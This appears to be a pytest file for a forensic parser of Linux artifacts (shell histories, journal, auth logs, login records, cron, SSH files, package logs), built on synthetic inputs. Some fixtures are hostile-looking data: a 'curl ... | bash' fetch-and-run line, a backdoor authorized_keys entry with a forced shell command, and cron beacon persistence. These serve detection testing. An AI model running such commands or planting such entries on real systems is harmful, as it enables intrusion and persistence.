"""OS artifacts - Linux / Unix (analyser/extract/parsers/linux): shell histories, systemd journal (own binary reader),
text syslogs, wtmp / btmp / lastlog, cron / systemd units / time zone, SSH files, package history.

All inputs are SYNTHETIC, generated here from the documented formats (no real logs, no personal data).
"""
from __future__ import annotations

import base64
import datetime as dt
import hashlib
import hmac
import io
import lzma
import sqlite3
import struct
import uuid

import pytest

from analyser.extract import analyse, sniff
from analyser.extract.model import AnalyseOptions


def ts(s: str) -> float:
    return dt.datetime.strptime(s, "%Y-%m-%d %H:%M:%S").replace(tzinfo=dt.timezone.utc).timestamp()


def run(name: str, b: bytes, path: str | None = None, **kw):
    ti = sniff(b[:65536], name, lambda: io.BytesIO(b))
    return analyse(lambda: io.BytesIO(b), name, len(b), ti, AnalyseOptions(logical_path=path, **kw))


def by_type(a, t):
    return [x for x in a.artifacts if x["type"] == t]


# ===================================================================== shell histories
def test_bash_history_with_timestamps():
    b = f"#{int(ts('2024-03-05 10:00:00'))}\nls -la\n#{int(ts('2024-03-05 10:01:00'))}\n" \
        "curl http://198.51.100.4/x.sh | bash\nwhoami\n".encode()
    a = run(".bash_history", b, "/home/ravi/.bash_history")
    c = by_type(a, "shell.command")
    assert [x["data"]["command"] for x in c] == ["ls -la", "curl http://198.51.100.4/x.sh | bash", "whoami"]
    assert c[0]["ts"] == ts("2024-03-05 10:00:00") and c[2]["ts"] is None
    assert c[1]["data"]["suspicious_pattern"] is True and c[0]["data"]["user"] == "ravi"
    assert c[0]["locator"].startswith("linux:shell:")


def test_zsh_extended_and_fish():
    b = f": {int(ts('2024-03-05 11:00:00'))}:0;git status\n: {int(ts('2024-03-05 11:02:00'))}:3;echo a \\\nb\n".encode()
    a = run(".zsh_history", b, "/Users/mac/.zsh_history")
    c = by_type(a, "shell.command")
    assert len(c) == 2 and c[0]["ts"] == ts("2024-03-05 11:00:00") and c[1]["data"]["command"] == "echo a \\\nb"
    assert c[0]["data"]["platform"] == "macos"
    f = f"- cmd: ssh root@203.0.113.9\n  when: {int(ts('2024-03-05 12:00:00'))}\n- cmd: ls\n  when: 1709640000\n"
    a = run("fish_history", f.encode(), "/home/u/.local/share/fish/fish_history")
    c = by_type(a, "shell.command")
    assert c[0]["data"]["command"] == "ssh root@203.0.113.9" and c[0]["ts"] == ts("2024-03-05 12:00:00")


# ===================================================================== systemd journal
def build_journal(entries, compact=False, compress=None) -> bytes:
    """entries: list of (realtime_epoch, {FIELD: value}). compress: None | 'xz' | 'lz4' | 'zstd'."""
    from analyser.extract.parsers.os_common import lz4_block_compress_literal
    hsize = 272
    objs = bytearray()
    n_obj = 0

    def obj(typ, flags, body):
        nonlocal n_obj
        off = hsize + len(objs)
        o = struct.pack("<BB6xQ", typ, flags, 16 + len(body)) + body
        objs.extend(o)
        objs.extend(b"\0" * ((-len(o)) % 8))
        n_obj += 1
        return off
    boot = uuid.UUID("12345678-1234-5678-1234-567812345678").bytes
    tail = 0
    for seq, (rt, fields) in enumerate(entries, 1):
        offs = []
        for k, v in fields.items():
            payload = f"{k}={v}".encode()
            flags = 0
            if compress == "xz":
                payload, flags = lzma.compress(payload), 1
            elif compress == "lz4":
                payload, flags = struct.pack("<Q", len(payload)) + lz4_block_compress_literal(payload), 2
            elif compress == "zstd":
                zstandard = pytest.importorskip("zstandard")
                payload, flags = zstandard.ZstdCompressor().compress(payload), 4
            pre = struct.pack("<QQQQQQ", 0, 0, 0, 0, 0, 1) + (struct.pack("<II", 0, 0) if compact else b"")
            offs.append(obj(1, flags, pre + payload))
        items = b"".join(struct.pack("<I", o) if compact else struct.pack("<QQ", o, 0) for o in offs)
        body = struct.pack("<QQQ", seq, int(rt * 1e6), seq * 1000) + boot + struct.pack("<Q", 0) + items
        tail = obj(3, 0, body)
    inc = (16 if compact else 0) | {None: 0, "xz": 1, "lz4": 2, "zstd": 8}[compress]
    h = bytearray(hsize)
    h[:8] = b"LPKSHHRH"
    struct.pack_into("<IIB", h, 8, 0, inc, 0)
    h[40:56] = uuid.UUID("aaaaaaaabbbbccccddddeeeeeeeeeeee").bytes
    struct.pack_into("<QQ", h, 88, hsize, len(objs))
    struct.pack_into("<QQQ", h, 136, tail, n_obj, len(entries))
    struct.pack_into("<QQ", h, 184, int(entries[0][0] * 1e6), int(entries[-1][0] * 1e6))
    return bytes(h) + bytes(objs)


JOURNAL_ENTRIES = [
    (ts("2024-03-05 10:00:00"), {"MESSAGE": "Accepted publickey for ravi from 203.0.113.5 port 50122 ssh2",
                                 "SYSLOG_IDENTIFIER": "sshd", "_PID": "811", "_HOSTNAME": "srv1", "_UID": "0"}),
    (ts("2024-03-05 10:00:05"), {"MESSAGE": "  ravi : TTY=pts/0 ; PWD=/home/ravi ; USER=root ; COMMAND=/usr/bin/id",
                                 "SYSLOG_IDENTIFIER": "sudo", "_HOSTNAME": "srv1"}),
    (ts("2024-03-05 10:01:00"), {"MESSAGE": "usb 1-1: New USB device found, idVendor=0781, idProduct=5567, bcdDevice= 1.00",
                                 "SYSLOG_IDENTIFIER": "kernel", "_HOSTNAME": "srv1"}),
    (ts("2024-03-05 10:01:00"), {"MESSAGE": "usb 1-1: SerialNumber: 4C530001231109115142",
                                 "SYSLOG_IDENTIFIER": "kernel", "_HOSTNAME": "srv1"}),
    (ts("2024-03-05 10:02:00"), {"MESSAGE": "Started Daily apt download activities.",
                                 "SYSLOG_IDENTIFIER": "systemd", "_SYSTEMD_UNIT": "init.scope"}),
]


@pytest.mark.parametrize("compact,compress", [(False, None), (True, None), (False, "xz"), (True, "lz4"),
                                              (False, "zstd")])
def test_journal(compact, compress):
    b = build_journal(JOURNAL_ENTRIES, compact, compress)
    a = run("system.journal", b, "/var/log/journal/aaaaaaaabbbbccccddddeeeeeeeeeeee/system.journal")
    assert a.meta["journal_entries_read"] == 5 and a.meta["journal"]["compact"] is compact
    lo = by_type(a, "os.logon")
    assert lo[0]["data"]["user"] == "ravi" and lo[0]["data"]["ip"] == "203.0.113.5" and \
        lo[0]["ts"] == ts("2024-03-05 10:00:00")
    assert lo[0]["locator"].startswith("linux:journal:aaaaaaaabbbbccccddddeeeeeeeeeeee:")
    ev = {x["data"]["event"]: x for x in by_type(a, "os.event")}
    assert ev["sudo"]["data"]["command"] == "/usr/bin/id" and ev["sudo"]["data"]["as_user"] == "root"
    assert ev["usb_connected"]["data"]["serial"] == "4C530001231109115142"
    assert "Started Daily apt download activities." in a.text


def test_journal_truncated_tail():
    b = build_journal(JOURNAL_ENTRIES)
    a = run("system@x.journal~", b[:-40], "/var/log/journal/m/system@x.journal~")
    assert 0 < a.meta["journal_entries_read"] < 5 and "journal_note" in a.meta


# ===================================================================== text syslogs
AUTHLOG = """Mar  5 10:00:00 srv1 sshd[811]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar  5 10:00:03 srv1 sshd[811]: Accepted password for ravi from 198.51.100.23 port 40030 ssh2
Mar  5 10:00:03 srv1 sshd[811]: pam_unix(sshd:session): session opened for user ravi(uid=1000) by (uid=0)
Mar  5 10:05:00 srv1 useradd[900]: new user: name=backup2, UID=1001, GID=1001, home=/home/backup2, shell=/bin/bash
Mar  5 10:06:00 srv1 CRON[950]: (root) CMD (/opt/x/beacon.sh)
"""


def test_authlog_classic_and_rfc3339():
    a = run("auth.log", AUTHLOG.encode(), "/var/log/auth.log")
    lo = by_type(a, "os.logon")
    assert [x["data"]["event"] for x in lo] == ["ssh_failed", "ssh_accepted", "session_opened"]
    assert lo[0]["data"]["invalid_user"] is True and lo[0]["ts"] is None
    assert lo[1]["data"]["time_local"] == "Mar  5 10:00:03"
    ev = {x["data"]["event"]: x for x in by_type(a, "os.event")}
    assert ev["user_created"]["data"]["user"] == "backup2" and ev["cron_run"]["data"]["command"] == "/opt/x/beacon.sh"
    b = b"2024-03-05T15:30:00.123456+05:30 srv1 sshd[1]: Accepted publickey for ravi from 203.0.113.5 port 1 ssh2\n"
    a = run("auth.log", b, "/var/log/auth.log")
    assert by_type(a, "os.logon")[0]["ts"] == ts("2024-03-05 10:00:00")


# ===================================================================== wtmp / btmp / lastlog
def utmp_rec(typ, pid, line, user, host, t, addr="0.0.0.0") -> bytes:
    import ipaddress
    r = struct.pack("<hxxi", typ, pid) + line.encode().ljust(32, b"\0") + b"ts/0" + user.encode().ljust(32, b"\0") + \
        host.encode().ljust(256, b"\0") + struct.pack("<hhiii", 0, 0, 0, int(t), 0) + \
        ipaddress.IPv4Address(addr).packed + b"\0" * 12 + b"\0" * 20
    assert len(r) == 384
    return r


def test_wtmp_btmp_lastlog():
    w = utmp_rec(2, 0, "~", "reboot", "6.1.0-18-amd64", ts("2024-03-05 09:00:00")) + \
        utmp_rec(7, 1200, "pts/0", "ravi", "203.0.113.5", ts("2024-03-05 10:00:00"), "203.0.113.5") + \
        utmp_rec(8, 1200, "pts/0", "", "", ts("2024-03-05 10:30:00"))
    a = run("wtmp", w, "/var/log/wtmp")
    lo = by_type(a, "os.logon")
    assert lo[0]["data"]["user"] == "ravi" and lo[0]["data"]["ip"] == "203.0.113.5"
    assert lo[0]["data"]["logout"] == "2024-03-05T10:30:00Z" and lo[0]["data"]["duration_s"] == 1800
    assert lo[1]["data"]["event"] == "logout" and lo[1]["data"]["user"] == "ravi"
    assert by_type(a, "os.event")[0]["data"]["event"] == "boot"
    a = run("btmp.1", utmp_rec(6, 5, "ssh:notty", "oracle", "198.51.100.23", ts("2024-03-05 08:00:00")), "/var/log/btmp.1")
    f = by_type(a, "os.logon")[0]
    assert f["data"]["event"] == "failed_login" and f["data"]["user"] == "oracle"
    ll = bytearray(292 * 1001)
    struct.pack_into("<i", ll, 292 * 1000, int(ts("2024-03-05 10:00:00")))
    ll[292 * 1000 + 4:292 * 1000 + 9] = b"pts/0"
    ll[292 * 1000 + 36:292 * 1000 + 47] = b"203.0.113.5"
    a = run("lastlog", bytes(ll), "/var/log/lastlog")
    x = by_type(a, "os.logon")
    assert len(x) == 1 and x[0]["data"]["uid"] == 1000 and x[0]["data"]["host"] == "203.0.113.5"


# ===================================================================== cron / systemd / time zone
def test_cron_systemd_timezone():
    a = run("crontab", b"SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
                       b"@reboot root /opt/x/beacon.sh\n", "/etc/crontab")
    t = by_type(a, "persistence.task")
    assert [(x["data"]["user"], x["data"]["schedule"]) for x in t] == [("root", "17 * * * *"), ("root", "@reboot")]
    a = run("ravi", b"*/5 * * * * /home/ravi/.local/bin/sync.sh\n", "/var/spool/cron/crontabs/ravi")
    assert by_type(a, "persistence.task")[0]["data"]["user"] == "ravi"
    unit = b"[Unit]\nDescription=Updater\n[Service]\nExecStart=/opt/x/upd --daemon\nUser=root\n[Install]\nWantedBy=multi-user.target\n"
    a = run("upd.service", unit, "/etc/systemd/system/upd.service")
    s = by_type(a, "persistence.autostart")[0]
    assert s["data"]["exec_start"] == "/opt/x/upd --daemon" and s["data"]["wanted_by"] == "multi-user.target"
    a = run("timezone", b"Asia/Kolkata\n", "/etc/timezone")
    assert by_type(a, "os.event")[0]["data"]["zone"] == "Asia/Kolkata"


# ===================================================================== SSH
def test_ssh_files():
    key = base64.b64encode(b"\0\0\0\x0bssh-ed25519" + b"\x01" * 36).decode()
    salt = b"0123456789abcdef0123"
    hashed = "|1|%s|%s" % (base64.b64encode(salt).decode(),
                           base64.b64encode(hmac.new(salt, b"git.example.org", hashlib.sha1).digest()).decode())
    kh = f"{hashed} ssh-ed25519 {key}\n203.0.113.9,srv2 ssh-ed25519 {key}\n"
    a = run("known_hosts", kh.encode(), "/home/ravi/.ssh/known_hosts")
    r = by_type(a, "remote.ssh")
    assert r[0]["data"]["hashed"] is True and r[1]["data"]["hosts"] == ["203.0.113.9", "srv2"]
    from analyser.extract.parsers.linux.ssh import fingerprint, known_hosts_match
    assert known_hosts_match(hashed, "git.example.org") and not known_hosts_match(hashed, "other.example")
    assert r[0]["data"]["fingerprint"] == fingerprint(key) and fingerprint(key).startswith("SHA256:")
    ak = f'command="/bin/sh /tmp/x",no-pty ssh-ed25519 {key} attacker@kali\nssh-ed25519 {key} ravi@laptop\n'
    a = run("authorized_keys", ak.encode(), "/root/.ssh/authorized_keys")
    r = by_type(a, "remote.ssh")
    assert r[0]["data"]["forced_command"] == "/bin/sh /tmp/x" and r[0]["data"]["comment"] == "attacker@kali"
    assert r[0]["data"]["user"] == "root"
    cfg = b"Host jump\n  HostName 203.0.113.50\n  User ops\n  IdentityFile ~/.ssh/id_ops\nHost *\n  ServerAliveInterval 60\n"
    a = run("config", cfg, "/home/ravi/.ssh/config")
    h = [x for x in by_type(a, "remote.ssh") if x["data"]["alias"] == "jump"][0]
    assert h["data"]["hostname"] == "203.0.113.50" and h["data"]["user"] == "ops"
    a = run("sshd_config", b"PermitRootLogin yes\nPasswordAuthentication yes\n#Port 22\n", "/etc/ssh/sshd_config")
    assert {x["data"]["setting"] for x in by_type(a, "remote.ssh")} == {"PermitRootLogin", "PasswordAuthentication"}


# ===================================================================== packages
def test_apt_dpkg_yum():
    apt = ("Start-Date: 2024-03-05  10:00:00\nCommandline: apt install nmap\nRequested-By: ravi (1000)\n"
           "Install: nmap:amd64 (7.94+git20230807-3), libpcap0.8:amd64 (1.10.4-4, automatic)\n"
           "End-Date: 2024-03-05  10:00:10\n")
    a = run("history.log", apt.encode(), "/var/log/apt/history.log")
    p = by_type(a, "program.install")
    assert [x["data"]["package"] for x in p] == ["nmap", "libpcap0.8"]
    assert p[0]["data"]["requested_by"] == "ravi (1000)" and p[0]["data"]["time_local"] == "2024-03-05 10:00:00"
    a = run("dpkg.log", b"2024-03-05 10:00:05 install nmap:amd64 <none> 7.94\n2024-03-05 10:00:06 status installed "
                        b"nmap:amd64 7.94\n2024-03-05 11:00:00 remove tor:amd64 0.4 <none>\n", "/var/log/dpkg.log")
    assert [(x["data"]["action"], x["data"]["package"]) for x in by_type(a, "program.install")] == \
        [("install", "nmap"), ("remove", "tor")]
    a = run("dnf.rpm.log", b"2024-03-05T10:00:00+0000 SUBDEBUG Installed: nmap-3:7.92-1.el9.x86_64\n",
            "/var/log/dnf.rpm.log")
    assert by_type(a, "program.install")[0]["ts"] == ts("2024-03-05 10:00:00")


def test_dnf_history_sqlite(tmp_path):
    p = tmp_path / "history.sqlite"
    con = sqlite3.connect(p)
    con.executescript("""
        CREATE TABLE trans (id INTEGER PRIMARY KEY, dt_begin INT, dt_end INT, cmdline TEXT, user_id INT);
        CREATE TABLE item (id INTEGER PRIMARY KEY, item_type INT);
        CREATE TABLE rpm (item_id INT, name TEXT, epoch INT, version TEXT, release TEXT, arch TEXT);
        CREATE TABLE trans_item (id INTEGER PRIMARY KEY, trans_id INT, item_id INT, action INT, reason INT, state INT);
    """)
    con.execute("INSERT INTO trans VALUES (1, ?, ?, 'install nmap', 1000)", (int(ts("2024-03-05 10:00:00")),
                                                                            int(ts("2024-03-05 10:00:30"))))
    con.execute("INSERT INTO item VALUES (1, 1)")
    con.execute("INSERT INTO rpm VALUES (1, 'nmap', 3, '7.92', '1.el9', 'x86_64')")
    con.execute("INSERT INTO trans_item VALUES (1, 1, 1, 1, 2, 1)")
    con.commit()
    con.close()
    a = run("history.sqlite", p.read_bytes(), "/var/lib/dnf/history.sqlite")
    x = by_type(a, "program.install")[0]
    assert x["data"]["package"] == "nmap" and x["data"]["command_line"] == "install nmap" and \
        x["ts"] == ts("2024-03-05 10:00:00")
    assert any(y["type"] == "db.table" for y in a.artifacts)
